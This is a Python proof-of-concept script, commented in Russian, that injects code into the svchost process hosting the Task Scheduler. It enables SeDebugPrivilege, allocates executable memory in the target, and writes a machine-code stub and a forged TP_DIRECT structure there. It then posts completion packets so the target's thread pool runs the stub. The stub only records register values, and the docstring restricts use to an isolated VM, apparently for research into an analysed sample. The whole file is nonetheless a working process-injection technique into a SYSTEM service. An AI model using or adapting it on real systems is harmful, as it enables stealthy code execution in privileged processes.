"""Маркерный инъектор через порт завершения (Remote TP_DIRECT Insertion).

Что делает:
  1. Находит PID процесса svchost.exe, который хостит службу Schedule.
  2. Перебирает хэндлы этого процесса и оставляет только IoCompletion.
  3. Открывает процесс с маской 0x478 (DUP_HANDLE + права на память).
  4. Пишет в цель маркерный stub и 72-байтовую структуру TP_DIRECT,
     в которой по смещению +0x38 лежит адрес stub.
  5. Дублирует хэндлы портов и кладёт в них completion-пакет с ключом —
     адресом структуры. Пул потоков цели вызывает stub.
  6. Stub пишет rcx/rdx/r8 в маркерную страницу и возвращается; скрипт
     читает маркер и печатает значения.

Полезной нагрузки нет: это проверка, что callback реально исполняется
в пуле целевого процесса. Только изолированная ВМ, запуск от администратора
с включённым SeDebugPrivilege.
"""

import ctypes
import ctypes.wintypes as wt
import os
import struct
import subprocess
import sys
import time

sys.stdout.reconfigure(encoding="utf-8", errors="replace")
sys.stderr.reconfigure(encoding="utf-8", errors="replace")

# kernel32/ntdll и структуры, нужные для NtOpenProcess и работы с памятью цели.
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
ntdll = ctypes.WinDLL("ntdll")
k32.GetCurrentProcess.restype = wt.HANDLE
k32.CloseHandle.argtypes = [wt.HANDLE]


class UNICODE_STRING(ctypes.Structure):
    _fields_ = [("Length", wt.USHORT), ("MaximumLength", wt.USHORT), ("Buffer", wt.LPWSTR)]


class OBJECT_ATTRIBUTES(ctypes.Structure):
    _fields_ = [("Length", wt.ULONG), ("RootDirectory", wt.HANDLE),
                ("ObjectName", ctypes.POINTER(UNICODE_STRING)), ("Attributes", wt.ULONG),
                ("SecurityDescriptor", ctypes.c_void_p),
                ("SecurityQualityOfService", ctypes.c_void_p)]


class CLIENT_ID(ctypes.Structure):
    _fields_ = [("UniqueProcess", wt.HANDLE), ("UniqueThread", wt.HANDLE)]


def enable_debug_privilege():
    """Включить SeDebugPrivilege в текущем процессе.

    Без него NtOpenProcess к процессу под SYSTEM вернёт ACCESS_DENIED.
    Запускать скрипт всё равно нужно от администратора.
    """
    advapi = ctypes.WinDLL("advapi32", use_last_error=True)

    class LUID(ctypes.Structure):
        _fields_ = [("LowPart", wt.DWORD), ("HighPart", wt.LONG)]

    class LUID_AND_ATTRIBUTES(ctypes.Structure):
        _fields_ = [("Luid", LUID), ("Attributes", wt.DWORD)]

    class TOKEN_PRIVILEGES(ctypes.Structure):
        _fields_ = [("PrivilegeCount", wt.DWORD), ("Privileges", LUID_AND_ATTRIBUTES * 1)]

    advapi.OpenProcessToken.argtypes = [wt.HANDLE, wt.DWORD, ctypes.POINTER(wt.HANDLE)]
    advapi.OpenProcessToken.restype = wt.BOOL
    advapi.LookupPrivilegeValueW.argtypes = [wt.LPCWSTR, wt.LPCWSTR, ctypes.POINTER(LUID)]
    advapi.LookupPrivilegeValueW.restype = wt.BOOL
    advapi.AdjustTokenPrivileges.argtypes = [wt.HANDLE, wt.BOOL,
                                             ctypes.POINTER(TOKEN_PRIVILEGES),
                                             wt.DWORD, ctypes.c_void_p, ctypes.c_void_p]
    advapi.AdjustTokenPrivileges.restype = wt.BOOL

    token = wt.HANDLE(0)
    if not advapi.OpenProcessToken(k32.GetCurrentProcess(), 0x28, ctypes.byref(token)):
        return False
    luid = LUID()
    if not advapi.LookupPrivilegeValueW(None, "SeDebugPrivilege", ctypes.byref(luid)):
        k32.CloseHandle(token)
        return False
    tp = TOKEN_PRIVILEGES()
    tp.PrivilegeCount = 1
    tp.Privileges[0].Luid = luid
    tp.Privileges[0].Attributes = 0x2
    ok = advapi.AdjustTokenPrivileges(token, False, ctypes.byref(tp), 0, None, None)
    err = ctypes.get_last_error()
    k32.CloseHandle(token)
    return bool(ok) and err != 1300


# Прототипы: без argtypes/restype ctypes на x64 может испортить handle/размер.
k32.VirtualAllocEx.argtypes = [wt.HANDLE, wt.LPVOID, ctypes.c_size_t, wt.DWORD, wt.DWORD]
k32.VirtualAllocEx.restype = wt.LPVOID
k32.WriteProcessMemory.argtypes = [wt.HANDLE, wt.LPVOID, wt.LPCVOID, ctypes.c_size_t,
                                   ctypes.POINTER(ctypes.c_size_t)]
k32.ReadProcessMemory.argtypes = [wt.HANDLE, wt.LPCVOID, wt.LPVOID, ctypes.c_size_t,
                                  ctypes.POINTER(ctypes.c_size_t)]
k32.DuplicateHandle.argtypes = [wt.HANDLE, wt.HANDLE, wt.HANDLE, ctypes.POINTER(wt.HANDLE),
                                wt.DWORD, wt.BOOL, wt.DWORD]
k32.PostQueuedCompletionStatus.argtypes = [wt.HANDLE, wt.DWORD, ctypes.c_size_t, ctypes.c_void_p]


def nt_open(pid, access):
    """Открыть процесс по PID через NtOpenProcess и вернуть (handle, status)."""
    oa = OBJECT_ATTRIBUTES()
    oa.Length = ctypes.sizeof(OBJECT_ATTRIBUTES)
    cid = CLIENT_ID(wt.HANDLE(pid), None)
    h = wt.HANDLE(0)
    st = ntdll.NtOpenProcess(ctypes.byref(h), wt.DWORD(access),
                             ctypes.byref(oa), ctypes.byref(cid))
    return (h.value if (st == 0 and h.value) else None), st


def system_handles():
    """Снять SystemHandleInformation (класс 64) с ростом буфера при STATUS_INFO_LENGTH_MISMATCH."""
    size = 1 << 20
    while True:
        buf = ctypes.create_string_buffer(size)
        ret = wt.ULONG(0)
        st = ntdll.NtQuerySystemInformation(64, buf, size, ctypes.byref(ret))
        if (st & 0xFFFFFFFF) == 0xC0000004:
            # Буфера не хватило: берём предложенный размер с запасом и повторяем.
            size = max(ret.value + 0x10000, size * 2)
            continue
        return (st & 0xFFFFFFFF), buf.raw[:ret.value]


def type_index_of_own_port():
    """Узнать индекс типа IoCompletion: создать свой порт и найти его в таблице хэндлов."""
    own = k32.CreateIoCompletionPort(wt.HANDLE(-1), None, 0, 0)
    st, data = system_handles()
    count = struct.unpack_from("<I", data, 0)[0]
    off = 16
    for _ in range(count):
        # Формат SYSTEM_HANDLE_TABLE_ENTRY_INFO: PID +8, handle +16, type index +30.
        pid = struct.unpack_from("<Q", data, off + 8)[0]
        h = struct.unpack_from("<Q", data, off + 16)[0]
        typ = struct.unpack_from("<H", data, off + 30)[0]
        if pid == os.getpid() and h == own:
            return typ
        off += 40
    return None


def ports_of(pid, ti):
    """Вернуть хэндлы цели, у которых PID совпадает с pid, а тип — IoCompletion (ti)."""
    st, data = system_handles()
    count = struct.unpack_from("<I", data, 0)[0]
    out = []
    off = 16
    for _ in range(count):
        p = struct.unpack_from("<Q", data, off + 8)[0]
        h = struct.unpack_from("<Q", data, off + 16)[0]
        t = struct.unpack_from("<H", data, off + 30)[0]
        if p == pid and t == ti:
            out.append(h)
        off += 40
    return out


def find_svchost(service):
    """Найти PID svchost.exe, в котором работает служба (например, Schedule)."""
    out = subprocess.check_output(["tasklist", "/svc", "/fo", "csv", "/nh"],
                                  text=True, encoding="cp866", errors="ignore")
    for line in out.splitlines():
        parts = [p.strip('"') for p in line.split('","')]
        if len(parts) >= 3 and parts[0].lower() == "svchost.exe" and service.lower() in parts[2].lower():
            return int(parts[1])
    return None


# 1. Цель — svchost службы Schedule, как в разобранном образце.
pid = find_svchost("Schedule")
if not pid:
    print("FAILED: svchost hosting Schedule not found (run as administrator)")
    sys.exit(1)
print("svchost Schedule PID:", pid)
print("SeDebugPrivilege:", "OK" if enable_debug_privilege() else "FAILED")

# 2. Узнаём тип IoCompletion и собираем порты цели.
ti = type_index_of_own_port()
ports = ports_of(pid, ti)
print("svchost IoCompletion ports:", [hex(h) for h in ports])

# 3. 0x478 = QUERY_INFORMATION (0x400) | DUP_HANDLE (0x40) |
#    VM_WRITE (0x20) | VM_READ (0x10) | VM_OPERATION (0x8).
#    DUP_HANDLE нужен, чтобы продублировать хэндл чужого IOCP.
hproc, st = nt_open(pid, 0x478)
if not hproc:
    sys.exit(1)

# 4. code_addr — RWX-память под stub; mark_addr — RW-память под маркер.
code_addr = k32.VirtualAllocEx(hproc, None, 0x1000, 0x3000, 0x40)
mark_addr = k32.VirtualAllocEx(hproc, None, 0x1000, 0x3000, 0x04)
written = ctypes.c_size_t(0)

# Stub: mov rax, mark_addr; mov [rax], rcx; mov [rax+8], rdx;
#       mov [rax+0x10], r8; ret.
# То есть callback просто сохраняет первые три аргумента и возвращается.
code = (b"\x48\xb8" + struct.pack("<Q", ctypes.cast(mark_addr, ctypes.c_void_p).value)
        + b"\x48\x89\x08\x48\x89\x50\x08\x4c\x89\x40\x10\xc3")
k32.WriteProcessMemory(hproc, code_addr, code, len(code), ctypes.byref(written))

# 5. Поддельная TP_DIRECT: 0x48 байт, по +0x38 — адрес callback.
#    Остальные поля нулевые; полный layout мы не проверяли.
ctx_addr = ctypes.cast(code_addr, ctypes.c_void_p).value + 0x200
ctx = bytearray(0x48)
struct.pack_into("<Q", ctx, 0x38, ctypes.cast(code_addr, ctypes.c_void_p).value)
buf = (ctypes.c_char * len(ctx)).from_buffer(ctx)
k32.WriteProcessMemory(hproc, ctypes.c_void_p(ctx_addr), buf, len(ctx), ctypes.byref(written))

# 6. Дублируем каждый IoCompletion-порт и кладём пакет с ключом = ctx_addr.
#    lpOverlapped = NULL: в этом пути пул идёт по ключу.
posted = 0
for h in ports:
    dup = wt.HANDLE(0)
    if k32.DuplicateHandle(hproc, wt.HANDLE(h), k32.GetCurrentProcess(),
                           ctypes.byref(dup), 0, False, 0x0002):
        if k32.PostQueuedCompletionStatus(dup, 0, ctx_addr, None):
            posted += 1

# 7. Ждём, пока воркер цели вызовет stub, и читаем маркер.
#    rcx = TP_CALLBACK_INSTANCE, rdx = адрес TP_DIRECT, r8 = 0.
time.sleep(2)
raw = ctypes.create_string_buffer(24)
got = ctypes.c_size_t(0)
k32.ReadProcessMemory(hproc, mark_addr, raw, 24, ctypes.byref(got))
rcx, rdx, r8 = struct.unpack("<QQQ", raw.raw[:24])
print("posted=%d rc=0x%x rdx=0x%x r8=0x%x" % (posted, rcx, rdx, r8))

if posted > 0 and rdx == ctx_addr:
    print("SUCCESS: callback executed in target process (rdx=0x%x)" % rdx)
else:
    print("FAILED: callback did not execute (posted=%d, rdx=0x%x, expected=0x%x)"
          % (posted, rdx, ctx_addr))
